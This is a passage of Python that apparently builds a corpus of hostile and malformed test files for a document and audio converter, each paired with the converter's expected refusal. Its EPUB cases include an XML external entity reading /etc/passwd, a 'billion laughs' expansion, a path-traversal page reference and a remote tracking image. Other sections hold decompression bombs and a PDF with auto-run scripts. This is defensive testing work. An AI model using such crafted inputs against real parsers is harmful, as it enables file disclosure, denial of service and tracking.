     "A PDF with a part of a page marked to be blacked out, and not yet blacked out: what is under the mark is still in the file. It is not split.",
     "pdf", node="fails", to="pdf", group="documents",
     note="This PDF marks parts of its pages to be blacked out that have not been taken out yet: what is under them is still in the file. Apply the redactions first, in the program that marked them")
# Only its second page, the one with scripts on it: the list of pages shortened, padded with
# spaces to the same length, so that every position in the file still holds.
kids = b"/Kids [10 0 R 12 0 R 14 0 R 16 0 R] /Count 4"
one = b"/Kids [12 0 R] /Count 1".ljust(len(kids))
assert FULL.count(kids) == 1
trap("scripts-everywhere.pdf", FULL.replace(kids, one),
     "A PDF with a script run on opening, one in its list of names, one on a page, one on a bookmark and one on a form field, and a link that starts a program. Split, none of them goes with its page.",
     "pdf", node="succeeds", to="pdf", group="documents", absent="SECRET")
trap("one-byte-out.pdf", FULL.replace(b"(SECRET-TITLE)", b"(SECRET-TITLE!)"),
     "A PDF with one byte added in the middle, so that every position after it is wrong. qpdf can repair that, and says so; a file that had to be repaired is not split.",
     "pdf", node="fails", to="pdf", group="documents",
     note="This PDF is damaged: qpdf had to repair it to read it, so it is not split")

# --- e-books: AZW3 and MOBI ----------------------------------------------------------------------
# A Kindle book is a list of numbered records, and tables that say which stretch of text is
# which page and which piece goes where. Every one of those is a number that can lie. A book
# may also be locked, and its text packed so that a few bytes stand for a great many.
import kindle as K  # noqa: E402

G = "books"
AZW3, MOBI = read("azw3", "sample.azw3"), read("mobi", "sample.mobi")
NOT_BOOK = "This file is not a valid Kindle book"
LOCKED = "This book is copy-protected (DRM), and Omsett does not unlock books. Only books without copy protection can be converted"
TOO_MUCH_TEXT = "This book unpacks to more text than Omsett will handle"


def piece_put_past_the_end(parts):
    """The table of pieces says the first goes two billion bytes into its page."""
    parts["pieces"] = K.table(K.PIECES, [(b"2000000000", 0x0F, [0, 0, 0, 0, 40])], b"\0")


def page_longer_than_the_book(parts):
    parts["pages"] = K.table(K.PAGES, [(b"SKEL0000000000", 0x05, [1, 0, 0x7FFFFFF])])


def page_with_no_pieces_listed(parts):
    """A page that says it is made of forty thousand pieces, with one in the table."""
    parts["pages"] = K.table(K.PAGES, [(b"SKEL0000000000", 0x05, [40000, 0, 60])])


def records_out_of_order(book: bytes) -> bytes:
    """The list of where each record starts, with two of them changed places."""
    return book[:78] + book[86:94] + book[78:86] + book[94:]


trap("truncated.azw3", AZW3[: len(AZW3) // 2],
     "A Kindle book cut off half-way. The list at its start names records that are no longer there.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("truncated.mobi", MOBI[: len(MOBI) // 2],
     "An older Kindle book cut off half-way.",
     "mobi", node="fails", note=NOT_BOOK, group=G)
trap("copy-protected.azw3", K.newer(locked=2),
     "A Kindle book with copy protection, as most bought from the Kindle store have. Its text is scrambled. Omsett does not unlock books, and says so.",
     "azw3", node="fails", note=LOCKED, group=G)
trap("copy-protected.mobi", K.older(locked=2),
     "An older Kindle book with copy protection.",
     "mobi", node="fails", note=LOCKED, group=G)
trap("text-of-two-gigabytes.azw3", K.newer(stated=0x7FFFFFFF),
     "A book of three short pages that says its text is two gigabytes long. Nothing is set aside for it.",
     "azw3", node="fails", note=TOO_MUCH_TEXT, group=G)
trap("phrase-that-is-itself.azw3", K.newer(huff=True, book={"circle": True}, chapters=[("One", "<p>A page with a ~ in it.</p>")]),
     "Kindle packs text as codes for phrases in a dictionary, and a phrase may be written in codes too. Here one phrase is the code for itself: unpacked without care, that never ends.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("phrases-that-double.azw3", K.newer(huff=True, book={"chain": 24}, chapters=[("One", "<p>" + chr(24) * 40 + "</p>")]),
     "A dictionary of twenty-four phrases, each the one before it twice over, and a page that uses the last of them forty times: a few bytes that would unpack to several hundred gigabytes.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("piece-put-past-the-end.azw3", K.newer(change=piece_put_past_the_end),
     "Each page of the newer kind of book is a frame and the pieces that go into it. Here a piece is to be put two billion bytes into a page of two hundred.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("page-longer-than-the-book.azw3", K.newer(change=page_longer_than_the_book),
     "The table of pages says the first page is a hundred and thirty megabytes long, in a book of three kilobytes.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("page-of-forty-thousand-pieces.azw3", K.newer(change=page_with_no_pieces_listed),
     "A page that says it is made of forty thousand pieces. The table of pieces holds three.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("records-out-of-order.azw3", records_out_of_order(AZW3),
     "The list of where each record starts, with two entries changed places, so that a record would end before it begins.",
     "azw3", node="fails", note=NOT_BOOK, group=G)
trap("no-pages.mobi", K.older(change=lambda parts: parts.update(text=b"<html><body></body></html>")),
     "A Kindle book with a title, an author, a picture and no pages.",
     "mobi", node="fails", note=NOT_BOOK, group=G)

trap("picture-that-is-not-there.azw3", K.newer(chapters=[("One", '<h1>One</h1><p>A picture: <img src="kindle:embed:00VV?mime=image/png" alt="Missing"/> and a link to <a href="kindle:pos:fid:00VV:off:0000000000">a page that is not there</a>.</p>')]),
     "A page that asks for picture number 1,023 of a book that has one, and links to a piece of a page that does not exist. The words are kept; nothing is asked for that is not in the book.",
     "azw3", node="succeeds", group="unusual")
trap("packed-the-kindle-way.azw3", read("azw3", "packed.azw3"),
     "A book whose text is in Kindle's own packing, a code for every phrase, as books from the Kindle store are.",
     "azw3", node="succeeds", group="unusual")
trap("not-packed-at-all.mobi", read("mobi", "unpacked.mobi"),
     "An older book whose text is not packed in any way.",
     "mobi", node="succeeds", group="unusual")
trap("kindle-book-named-as-epub.epub", AZW3,
     "A Kindle book with an EPUB's name. The two are nothing alike inside; it is read as what it is.",
     "azw3", node="succeeds", mismatch=True, group="identity")
trap("words-named-as-a-book.azw3", b"BOOKMOBI is how a Kindle book says what it is, sixty bytes in. This is a sentence.\n",
     "A sentence with a Kindle book's name.",
     "unknown", group="identity")

# --- books: EPUB ------------------------------------------------------------------------------------
import epub as E  # noqa: E402

G = "books"
EPUB = read("epub", "sample.epub")
NOT_EPUB = "This file is not a valid EPUB book"
BOOK_TOO_LARGE = "This book is too large to convert in a browser"
SCRAMBLED = '<?xml version="1.0"?><encryption xmlns="urn:oasis:names:tc:opendocument:xmlns:container" xmlns:enc="http://www.w3.org/2001/04/xmlenc#"><enc:EncryptedData><enc:EncryptionMethod Algorithm="%s"/><enc:CipherData><enc:CipherReference URI="%s"/></enc:CipherData></enc:EncryptedData></encryption>'


def list_with(head):
    def change(parts):
        parts["OEBPS/content.opf"] = parts["OEBPS/content.opf"].replace('<?xml version="1.0" encoding="utf-8"?>\n', '<?xml version="1.0" encoding="utf-8"?>\n' + head, 1).replace("&amp;a8;", "&a8;").replace("&amp;x;", "&x;")
    return change


def contents_five_thousand_deep(parts):
    del parts["OEBPS/nav.xhtml"]
    parts["OEBPS/content.opf"] = parts["OEBPS/content.opf"].replace('<item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>', "")
    point = '<navPoint id="n"><navLabel><text>Deeper</text></navLabel><content src="text/title.xhtml"/>'
    parts["OEBPS/toc.ncx"] = '<?xml version="1.0"?><ncx xmlns="http://www.daisy.org/z3986/2005/ncx/" version="2005-1"><navMap>' + point * 5000 + "</navPoint>" * 5000 + "</navMap></ncx>"


def list_names_what_is_not_there(parts):
    for name in [key for key in parts if key.startswith("OEBPS/text/")]:
        del parts[name]


trap("truncated.epub", EPUB[: len(EPUB) // 2],
     "An EPUB that stops half-way: the list of what it holds, which is at the end, is gone.",
     "epub", node="fails", note=NOT_EPUB, group=G)
trap("copy-protected.epub", E.book(extra=[("META-INF/encryption.xml", SCRAMBLED % ("http://www.w3.org/2001/04/xmlenc#aes128-cbc", "OEBPS/text/title.xhtml")), ("META-INF/rights.xml", "<rights/>")]),
     "An EPUB that says its pages are locked (copy protection, DRM). It is refused with the reason; Omsett does not unlock books.",
     "epub", node="fails", note=LOCKED, group=G)
trap("shorthand-that-multiplies.epub", E.book(title="&a8;", change=list_with("<!DOCTYPE l [" + xml_entities.decode() + "]>\n")),
     'The "billion laughs" as a book\'s title: one word that stands for a gigabyte of the letter a.',
     "epub", node="fails", note=NOT_EPUB, group=G)
trap("reads-a-local-file.epub", E.book(title="&x;", change=list_with('<!DOCTYPE l [<!ENTITY x SYSTEM "file:///etc/passwd">]>\n')),
     "A book whose title asks the reader to fetch a file from the computer and print it.",
     "epub", node="fails", note=NOT_EPUB, group=G)
trap("bomb-inside.epub", E.book(pages=[("title.xhtml", "One", "<p>x</p>" + " " * (300 * 1024 * 1024))]),
     "A book with one page that is three hundred megabytes of spaces, packed to 290 kilobytes.",
     "epub", node="fails", note=BOOK_TOO_LARGE, group=G)
trap("pages-that-add-up.epub", E.book(pages=[("p%d.xhtml" % n, "Page", "<p>x</p>" + " " * (24 * 1024 * 1024)) for n in range(3)]),
     "A book of three pages, each twenty-four megabytes of spaces: every page is under the limit for a page, and together they are past the limit for a book.",
     "epub", node="fails", note=BOOK_TOO_LARGE, group=G)
trap("page-of-a-million-line-breaks.epub", E.book(pages=[("title.xhtml", "One", '<p><img src="https://elsewhere.example/watch.png" alt="x"/></p>' + "<br/>" * 1000000)]),
     "A page that asks another site for a picture and then holds a million line breaks. A reader that looks at only so much of a page would stop before it reached the picture, and carry it across. The page is refused for its size instead.",
     "epub", node="fails", note="This book has a page with more in it than Omsett will handle", group=G)
trap("page-three-thousand-deep.epub", E.book(pages=[("title.xhtml", "One", "<div>" * 3000 + "<p>Deep.</p>" + "</div>" * 3000)]),
     "A page nested three thousand tags deep. How deep a browser can read before it fails differs from one to the next, so the limit is stated and checked first.",
     "epub", node="fails", note="This file is nested too deeply to convert", group=G)
trap("locked-under-another-name.epub", E.book(extra=[("META-INF/ENCRYPTION.XML", SCRAMBLED % ("http://www.w3.org/2001/04/xmlenc#aes256-cbc", "OEBPS/text/title.xhtml")), ("META-INF/license.lcpl", "{}")]),
     "A locked book whose list of what is scrambled is named in capitals, with a lending licence beside it.",
     "epub", node="fails", note=LOCKED, group=G)
trap("pages-that-are-not-there.epub", E.book(change=list_names_what_is_not_there),
     "A book whose list names three pages, none of which is in the file.",
     "epub", node="fails", note="This book has no pages in it", group=G)
trap("page-outside-the-book.epub", E.book(change=lambda parts: parts.update({"OEBPS/content.opf": parts["OEBPS/content.opf"].replace('href="text/notes.xhtml"', 'href="../../../../etc/passwd"')})),
     "A book whose list names, as one of its pages, a file four folders above the book. A name that leads out of the book names nothing; the pages that are in it are read.",
     "epub", node="succeeds", absent="root:", group=G)
trap("fetches-a-picture.epub", E.book(pages=[("title.xhtml", "One", '<h1>One</h1><p>A picture kept somewhere else: <img src="https://elsewhere.example/watch.png" alt="A square"/></p><p style="background: url(https://elsewhere.example/b.png)">Text.</p>')], style='@import url("https://elsewhere.example/a.css");\n'),
     "A page that asks another site for a picture, and a stylesheet that asks it for another stylesheet. Opening the book would tell that site it had been opened. Neither is carried; the picture's description is.",
     "epub", node="succeeds", absent="elsewhere.example", group=G)
trap("contents-five-thousand-deep.epub", E.book(change=contents_five_thousand_deep),
     "A list of contents nested five thousand entries deep. No book is, and the reader of such lists stops long before.",
     "epub", node="fails", note=NOT_EPUB, group=G)
trap("fonts-scrambled.epub", E.book(extra=[("META-INF/encryption.xml", SCRAMBLED % ("http://www.idpf.org/2008/embedding", "OEBPS/fonts/a.otf")), ("OEBPS/fonts/a.otf", b"\0" * 64)]),
     "A book whose fonts are scrambled so that they work only inside it, which many publishers do. That is not copy protection: the pages can be read, and are.",
     "epub", node="succeeds", group="unusual")
trap("tags-written-closed.epub", E.book(pages=[("title.xhtml", "One", '<h1>One</h1><div/><a id="mark"/><p>After the mark.</p><script/><p>After the script.</p><textarea/><p>The last words.</p>')]).replace(b"<title>One</title>", b"<title/>            "),
     "A page whose tags are written closed, as XML allows: a title, a script and a mark with nothing in them. Read as a web page, each would swallow everything after it.",
     "epub", node="succeeds", group="unusual")
trap("everything-after-is-text.epub", E.book(pages=[("title.xhtml", "One", "<h1>One</h1><p>Before.</p><plaintext/><p>After.</p>"), ("two.xhtml", "Two", "<h1>Two</h1><p>The second page.</p>")]),
     "A page with a tag that tells a browser everything after it is plain text, to the end of the file. Joined to the next page, it would turn the rest of the book into text with its tags showing.",
     "epub", node="succeeds", absent="&lt;h1", group="unusual")
trap("the-older-kind.epub", read("epub", "older.epub"),
     "A book as EPUB 2 wrote it: the older list of contents, a document type on every file, and a cover that is a drawing with the picture in it.",
     "epub", node="succeeds", group="unusual")
trap("document-named-as-a-book.epub", read("docx", "sample.docx"),
     "A Word document with an EPUB's name. Both are ZIPs; it is read as what it is.",
     "docx", node="succeeds", mismatch=True, group="identity")

# --- sound: WAV, AIFF, AU -------------------------------------------------------------------------
# Sound stored unpacked is a label and then numbers. The label gives lengths, and a reader that
# believes them reads past the end of the file, or sets aside room for hours of sound that are
# not there. So here are labels that lie about how much sound follows, how many channels it has
# and how fast it runs; files cut short; sound that is packed after all; and parts in an order
# nobody expects. Each is converted to WAV (an AIFF if it is a WAV already).
import sound as S  # noqa: E402

G = "sound"
WAV, AIFF, AU = read("wav", "sample.wav"), read("aiff", "sample.aiff"), read("au", "sample.au")
PCM = S.whole(S.PAIRS, 2, True)
PCM_BIG = S.whole(S.PAIRS, 2, False)
CUT = "This %s says it holds more sound than the file has. It may have been cut short"
NOT_SOUND = "This file is not a valid %s file"
SILENT = "This %s has no sound in it"
PACKED_AS = "This %s holds its sound as %s, which Omsett cannot read yet. It reads sound that is stored unpacked"
PACKED = "This %s holds its sound packed, which Omsett cannot read yet. It reads sound that is stored unpacked"


def sound(name, data, why, detect, **more):
    trap(name, data, why, detect, **{"group": G, **more})


sound("truncated.wav", WAV[: len(WAV) // 2],
      "A WAV cut off half-way, as a download cut short is. Its label promises twice the sound the file holds.",
      "wav", node="fails", note=CUT % "WAV")
sound("truncated.aiff", AIFF[: len(AIFF) // 2],
      "An AIFF cut off half-way.",
      "aiff", node="fails", note=CUT % "AIFF")
sound("truncated.au", AU[: len(AU) // 2],
      "An AU cut off half-way.",
      "au", node="fails", note=CUT % "AU")
# Wave64 and RF64: WAV's label in containers with eight-byte lengths, which can claim far more.
W64_TAIL = bytes([0xF3, 0xAC, 0xD3, 0x11, 0x8C, 0xD1, 0x00, 0xC0, 0x4F, 0x8E, 0xDB, 0x8A])
W64_RIFF = bytes([0x72, 0x69, 0x66, 0x66, 0x2E, 0x91, 0xCF, 0x11, 0xA5, 0xD6, 0x28, 0xDB, 0x04, 0xC1, 0x00, 0x00])


def riff_parts(wav):
    """The parts of a WAV, in order, as (name, body)."""
    out, at = [], 12
    while at + 8 <= len(wav):
        size = struct.unpack_from("<I", wav, at + 4)[0]
        out.append((wav[at : at + 4], wav[at + 8 : at + 8 + size]))
        at += 8 + size + size % 2
    return out


def w64_of(wav, cut=None):
    """The same parts in Sony's Wave64: sixteen-byte names, eight-byte lengths, every eighth byte."""
    body = b""
    for name, part in riff_parts(wav):
        whole = 24 + len(part)
        body += name + W64_TAIL + struct.pack("<Q", whole) + part + b"\0" * ((8 - whole % 8) % 8)
    return W64_RIFF + struct.pack("<Q", 40 + len(body)) + b"wave" + W64_TAIL + body


def rf64_of(wav, sound_length=None):
    """The same parts as RF64: lengths in a table at the front, and the sound's own marked unknown."""
    parts = riff_parts(wav)
    data = next(part for name, part in parts if name == b"data")
    table = b"ds64" + struct.pack("<IQQQI", 28, 0, sound_length if sound_length is not None else len(data), len(data) // 4, 0)
    rest = b"".join(name + struct.pack("<I", 0xFFFFFFFF if name == b"data" else len(part)) + part + b"\0" * (len(part) % 2) for name, part in parts)
    return b"RF64" + struct.pack("<I", 0xFFFFFFFF) + b"WAVE" + table + rest


W64 = w64_of(WAV)
sound("truncated.w64", W64[: len(W64) // 2],
      "A Wave64 cut off half-way. Its label promises twice the sound the file holds.",
      "w64", node="fails", note=CUT % "Wave64")
broken = bytearray(W64)
struct.pack_into("<Q", broken, 40 + 16, 3)
sound("part-shorter-than-its-head.w64", bytes(broken),
      "A Wave64 whose first part says it is three bytes long, shorter than the twenty-four of its own name and length. A reader that subtracted would go backwards.",
      "w64", node="fails", note=NOT_SOUND % "Wave64")
RF64 = rf64_of(WAV)
sound("truncated-rf64.wav", RF64[: len(RF64) // 2],
      "An RF64 cut off half-way. The table at its front promises twice the sound the file holds.",
      "wav", node="fails", note=CUT % "WAV")
sound("rf64-says-a-terabyte.wav", rf64_of(WAV, sound_length=1 << 40),
      "An RF64 whose table of lengths says its sound is a terabyte long. The length is compared with the file before anything is set aside for it.",
      "wav", node="fails", note=CUT % "WAV")
untabled = bytearray(RF64)
untabled[12:16] = b"JUNK"
sound("rf64-without-its-table.wav", bytes(untabled),
      "An RF64 with no table of lengths, so that nothing says how long its sound is. It is refused, not read to the end of the file.",
      "wav", node="fails", note=NOT_SOUND % "WAV")
sound("says-four-gigabytes.wav", S.wav(PCM, said=0xFFFFFFF0),
      "A quarter of a second of sound that says it is four gigabytes long. Nothing is set aside for sound that is not there: the length is compared with the file first.",
      "wav", node="fails", note=CUT % "WAV")
sound("two-billion-moments.aiff", S.aiff(PCM_BIG, frames=0x7FFFFFFF),
      "An AIFF whose label counts two billion moments of sound, in a file of eleven thousand bytes.",
      "aiff", node="fails", note=CUT % "AIFF")
sound("four-billion-channels.au", S.au(PCM_BIG, channels=4_000_000_000),
      "An AU that says it has four billion channels.",
      "au", node="fails", note="This AU says it has 4,000,000,000 channels of sound. Omsett reads up to 64")
sound("no-channels.wav", S.wav(PCM, channels=0, block=4),
      "A WAV that says it has no channels at all. Dividing by that number would be dividing by nothing.",
      "wav", node="fails", note=NOT_SOUND % "WAV")
sound("fewer-than-no-channels.aiff", S.aiff(PCM_BIG, common=struct.pack(">hIh", -2, S.FRAMES, 16) + S.extended(S.RATE)),
      "An AIFF that says it has minus two channels.",
      "aiff", node="fails", note=NOT_SOUND % "AIFF")
sound("no-rate.wav", S.wav(PCM, rate=0),
      "A WAV that plays at nothing a second: no length of time could be worked out for it.",
      "wav", node="fails", note=NOT_SOUND % "WAV")
sound("endless-rate.aiff", S.aiff(PCM_BIG, common=struct.pack(">hIh", 2, S.FRAMES, 16) + b"\x7F\xFF" + b"\x80" + b"\0" * 7),
      "An AIFF whose rate is written as infinity, which the ten bytes AIFF uses for a rate are able to say.",
      "aiff", node="fails", note=NOT_SOUND % "AIFF")
sound("moment-of-the-wrong-size.wav", S.wav(PCM, block=3),
      "A WAV that says each moment of sound is three bytes, where two channels of two bytes make four.",
      "wav", node="fails", note=NOT_SOUND % "WAV")
sound("no-sound.wav", S.wav(b""),
      "A WAV with a sound label and no sound after it.",
      "wav", node="fails", note=SILENT % "WAV")
sound("no-sound-part.aiff", b"FORM" + struct.pack(">I", 30) + b"AIFF" + S.part(b"COMM", struct.pack(">hIh", 2, 0, 16) + S.extended(S.RATE), little=False),
      "An AIFF that says it holds no moments of sound and leaves the part for sound out, which the format allows.",
      "aiff", node="fails", note=SILENT % "AIFF")
sound("label-missing.wav", b"RIFF" + struct.pack("<I", 4 + 8 + len(PCM)) + b"WAVE" + S.part(b"data", PCM),
      "A WAV with its sound and without the part that says how the sound is stored. Numbers with no label cannot be read as anything.",
      "wav", node="fails", note=NOT_SOUND % "WAV")
sound("mp3-inside.wav", S.wav(PCM, kind=0x55),
      "A WAV whose label says the sound inside is MP3. A WAV may hold packed sound; Omsett reads the unpacked kinds, and says which kind this is.",
      "wav", node="fails", note=PACKED_AS % ("WAV", "MP3"))
sound("packing-unnamed.wav", S.wav(PCM, extensible=True).replace(S.ORDINARY, b"\x11" * 14),
      "A WAV with the longer label, whose kind is given as one that belongs to somebody's own program.",
      "wav", node="fails", note=PACKED % "WAV")
sound("adpcm.aifc", S.aiff(PCM_BIG, how=b"ima4", name=b"IMA 4:1"),
      "An AIFF-C whose four letters say its sound is packed as ADPCM.",
      "aiff", node="fails", note=PACKED_AS % ("AIFF", "ADPCM"))
sound("adpcm.au", S.au(PCM_BIG, how=23),
      "An AU whose sound is packed as ADPCM.",
      "au", node="fails", note=PACKED_AS % ("AU", "ADPCM"))
sound("sound-starts-in-the-label.au", S.au(PCM_BIG, start=8),
      "An AU that says its sound starts eight bytes in, which is inside its own six numbers.",
      "au", node="fails", note=NOT_SOUND % "AU")
sound("sound-starts-past-the-end.au", S.au(PCM_BIG, start=0x7FFFFFFF),
      "An AU that says its sound starts two gigabytes into a file of eleven thousand bytes.",
      "au", node="fails", note=CUT % "AU")
sound("sound-set-in-past-its-end.aiff", S.aiff(PCM_BIG).replace(b"SSND" + struct.pack(">II", 8 + len(PCM_BIG), 0), b"SSND" + struct.pack(">II", 8 + len(PCM_BIG), 0x7FFFFFFF)),
      "An AIFF may set its sound a little way into its part. This one sets it two gigabytes in.",
      "aiff", node="fails", note=NOT_SOUND % "AIFF")
sound("five-thousand-empty-parts.wav", b"RIFF" + struct.pack("<I", 4 + 8 * 5000) + b"WAVE" + S.part(b"JUNK", b"") * 5000 + S.wav(PCM)[12:],
      "Five thousand empty parts before the label. A WAV has a handful; past four thousand, Omsett stops looking.",
      "wav", node="fails", note=NOT_SOUND % "WAV")
sound("part-runs-past-the-end.wav", b"RIFF" + struct.pack("<I", 100) + b"WAVE" + S.part(b"LIST", b"INFO", size=0x7FFFFFF0) + S.wav(PCM)[12:],
      "A part before the label that says it is two gigabytes long. Followed, it leads nowhere, and the label is never reached.",
      "wav", node="fails", note=NOT_SOUND % "WAV")

sound("length-not-given.wav", S.wav(PCM, said=0xFFFFFFFF, riff=0xFFFFFFFF),
      "A WAV written as it was recorded, by a program that did not yet know how long it would be: its lengths are all ones. Everything after the label is the sound.",
      "wav", node="succeeds", group="unusual")
sound("length-not-given.au", S.au(PCM_BIG, said=0xFFFFFFFF),
      "The same in an AU, where a length of all ones is the stated way of saying it was not known.",
      "au", node="succeeds", group="unusual")
sound("label-after-the-sound.aiff", S.aiff(PCM_BIG, sound_first=True),
      "An AIFF with its sound first and the part that describes it after. The format allows any order.",
      "aiff", node="succeeds", group="unusual")
sound("sound-set-in.aiff", S.aiff(PCM_BIG, skip=16),
      "An AIFF whose sound is set sixteen bytes into its part, as was once done to line it up for a disk.",
      "aiff", node="succeeds", group="unusual")
sound("two-labels.wav", S.wav(PCM, before=S.part(b"fmt ", struct.pack("<HHIIHH", 1, 1, 1, 1, 1, 8))),
      "A WAV with two labels that disagree. The first is the one a reader meets, and the one that is used.",
      "wav", node="succeeds", group="unusual")
sound("ends-mid-moment.wav", S.wav(PCM + b"\x01\x02\x03"),
      "A WAV with three bytes more than a whole number of moments. The stray bytes are not sound and are left off.",
      "wav", node="succeeds", group="unusual")
sound("notes-run-past-their-end.wav", S.wav(PCM, after=S.part(b"LIST", b"INFO" + b"INAM" + struct.pack("<I", 0x7FFFFFFF) + b"Title")),
      "A sound WAV whose list of notes holds one that says it is two gigabytes long. The notes are not followed past their end, and the sound converts.",
      "wav", node="succeeds", group="unusual")
sound("old-mac.aiff", read("aiff", "old-mac.aiff"),
      "A sound as an early Macintosh recorded it: one byte to a number, and 22,254.545 of them a second. WAV cannot state the fraction, and the result says what was written instead.",
      "aiff", node="succeeds", group="unusual")
sound("telephone.au", read("au", "telephone.au"),
      "Sound in µ-law, the code telephone lines use: eight bits standing for sixteen. It is unpacked to the sixteen.",
      "au", node="succeeds", group="unusual")

sound("sound-named-as-music.mp3", WAV,
      "A WAV with an MP3's name.",
      "wav", node="succeeds", mismatch=True, group="identity")
sound("words-named-as-sound.wav", b"RIFFs and WAVEs: notes on a guitar part.\n",
      "Text that opens with the four letters a WAV opens with.",
      "unknown", group="identity")
sound("film-named-as-sound.wav", b"RIFF" + struct.pack("<I", 4 + len(WAV) - 12) + b"AVI " + WAV[12:],
      "A file that opens as a WAV does and then says it is a film.",
      "unregistered", group="identity")
sound("larger-than-wav-allows.wav", b"RF64" + b"\xFF\xFF\xFF\xFF" + WAV[8:],
      "A WAV that calls itself RF64, the form made for recordings past four gigabytes, but has none of the table of lengths that form must begin with. It is known as a WAV and refused.",
      "wav", node="fails", note=NOT_SOUND % "WAV", group="identity")

# FLAC packs the same numbers without loss, and says a great deal more about itself: a checksum
# on the start of every stretch of sound, another on the whole of each stretch, and one on all
# the sound there is. So there is more to lie about, and a packed file can claim to hold far
# more than its size. These are built bit by bit (flac.py) so that each is wrong in one way only.
import flac as F  # noqa: E402

FLAC = read("flac", "sample.flac")
DAMAGED = "This FLAC is damaged: part of it does not match its own checksum"
WRONG_SOUND = "This FLAC is damaged: the sound it unpacks to is not the sound its checksum was made from"
TOO_MUCH = "This FLAC unpacks to more sound than Omsett can hold in a browser (1 GB)"
ON_TRUST = "This FLAC does not say how much sound it holds, and unpacks to more than Omsett will take on trust (256 MB)"
PLAINLY = F.flac(S.PAIRS)
QUIET = [(0,)] * 65535


def one_stretch(writers, count=1024, channels=2, total=None, depth=16, **more):
    """A FLAC of one stretch, for a stretch that is wrong in some way."""
    return b"fLaC" + F.part(0, F.label(S.RATE, channels, depth, count if total is None else total, block=count), last=True) + F.stretch(0, count, writers, depth, **more)


def left_and_right(make, frames=None):
    frames = S.PAIRS[:1024] if frames is None else frames
    return [make([frame[c] for frame in frames]) for c in range(2)]


sound("truncated.flac", FLAC[: len(FLAC) // 2],
      "A FLAC cut off half-way. The bits run out in the middle of a stretch of sound.",
      "flac", node="fails", note=CUT % "FLAC")
sound("one-byte-changed.flac", patched(PLAINLY, len(PLAINLY) - 300, bytes([PLAINLY[len(PLAINLY) - 300] ^ 0xFF])),
      "A sound FLAC with one byte of its sound changed. Every stretch carries a checksum of itself, and this one no longer matches.",
      "flac", node="fails", note=DAMAGED)
sound("first-checksum-wrong.flac", one_stretch(left_and_right(lambda column: F.plain(column, 16)), check=0x5A),
      "A FLAC whose first stretch opens with the wrong checksum for its own first few bytes: the bytes that say how long it is and how it is stored.",
      "flac", node="fails", note=DAMAGED)
sound("checksum-of-other-sound.flac", F.flac(S.PAIRS, md5=F.checksum(S.PAIRS[::-1], 16)),
      "A FLAC in which every stretch checks out, and the checksum of all the sound is for some other sound. What was unpacked is not what was packed, and it is not handed on.",
      "flac", node="fails", note=WRONG_SOUND)
sound("eight-days-of-sound.flac", b"fLaC" + F.part(0, F.label(S.RATE, 8, 32, (1 << 36) - 1), last=True) + F.stretch(0, 4096, [F.constant(0, 32)] * 8, 32),
      "A FLAC of a few dozen bytes whose label says it holds 68 billion moments of sound in eight channels. It is turned away on what the label says, before any room is made.",
      "flac", node="fails", note=TOO_MUCH)
sound("silence-without-end.flac", b"fLaC" + F.part(0, F.label(S.RATE, 8, 24, 0, b"\0" * 16, block=65535), last=True) + b"".join(F.stretch(i, 65535, [F.constant(0, 24)] * 8, 24) for i in range(220)),
      "The same trick without the warning: the label says nothing of how much sound there is, and each stretch of thirty bytes unpacks to a megabyte and a half of silence. Unpacking stops at 256 MB.",
      "flac", node="fails", note=ON_TRUST)
sound("says-less-than-it-holds.flac", F.flac(S.PAIRS, total=1000),
      "A FLAC whose label counts a thousand moments of sound, with more than that in its first stretch alone.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("says-more-than-it-holds.flac", F.flac(S.PAIRS, total=50_000),
      "A FLAC whose label counts fifty thousand moments of sound and which holds under three thousand.",
      "flac", node="fails", note=CUT % "FLAC")
sound("stretch-of-one-channel.flac", one_stretch([F.plain([frame[0] for frame in S.PAIRS[:1024]], 16)]),
      "A FLAC whose label says two channels and whose first stretch says it has one.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("guess-from-numbers-not-there.flac", one_stretch(left_and_right(lambda column: F.guessed(column, 16, order=4), S.PAIRS[:8]), count=2),
      "A stretch of two moments that is to be guessed from the four before each. A reader that did not check would read numbers from before the start of its own table.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("nothing-but-zeros.flac", PLAINLY[:42] + bytes([0xFF, 0xF8, 0xA0, 0x18, 0x00, F.crc8(bytes([0xFF, 0xF8, 0xA0, 0x18, 0x00])), 0x10, 0x00]) + b"\0" * 4096,
      "A stretch whose differences are written in the code that counts zeros, followed by nothing but zeros. The count is followed to the end of the file and no further.",
      "flac", node="fails", note=CUT % "FLAC")
sound("difference-wider-than-a-number.flac", one_stretch(left_and_right(lambda column: F.guessed(column, 16, order=0, k=30, long=True), [(20 << 30, 0)] * 16), count=16),
      "A difference written as twenty times a billion, where no number in a FLAC is wider than thirty-two bits.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("louder-than-its-bits.flac", one_stretch(left_and_right(lambda column: F.guessed(column, 16, order=1, k=13), [(30000 + 20 * i, 0) for i in range(1024)])),
      "Sixteen-bit sound whose differences add up to numbers that sixteen bits cannot hold. Written out, they would wrap round into noise.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("packed-in-a-way-not-yet-invented.flac", one_stretch(left_and_right(lambda column: F.guessed(column, 16, order=2, kind=5))),
      "A stretch packed in a way FLAC sets aside for the future and has never defined.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("label-of-the-wrong-size.flac", b"fLaC" + F.part(0, F.label(S.RATE, 2, 16, 1024)[:20], last=True) + PLAINLY[42:],
      "A FLAC whose first part, which is always thirty-four bytes, is twenty.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")
sound("two-thousand-empty-parts.flac", PLAINLY[:4] + F.part(0, PLAINLY[8:42]) + F.part(1, b"") * 2000 + PLAINLY[42:],
      "Two thousand empty parts between the label and the sound, none of them saying it is the last.",
      "flac", node="fails", note=NOT_SOUND % "FLAC")

sound("differences-written-plainly.flac", F.flac(S.PAIRS, make=lambda column, depth: F.guessed(column, depth, order=1, escape=17)),
      "A FLAC that guesses each number and then writes how far off it was plainly, in seventeen bits, where the usual code would do. Allowed, and almost never seen.",
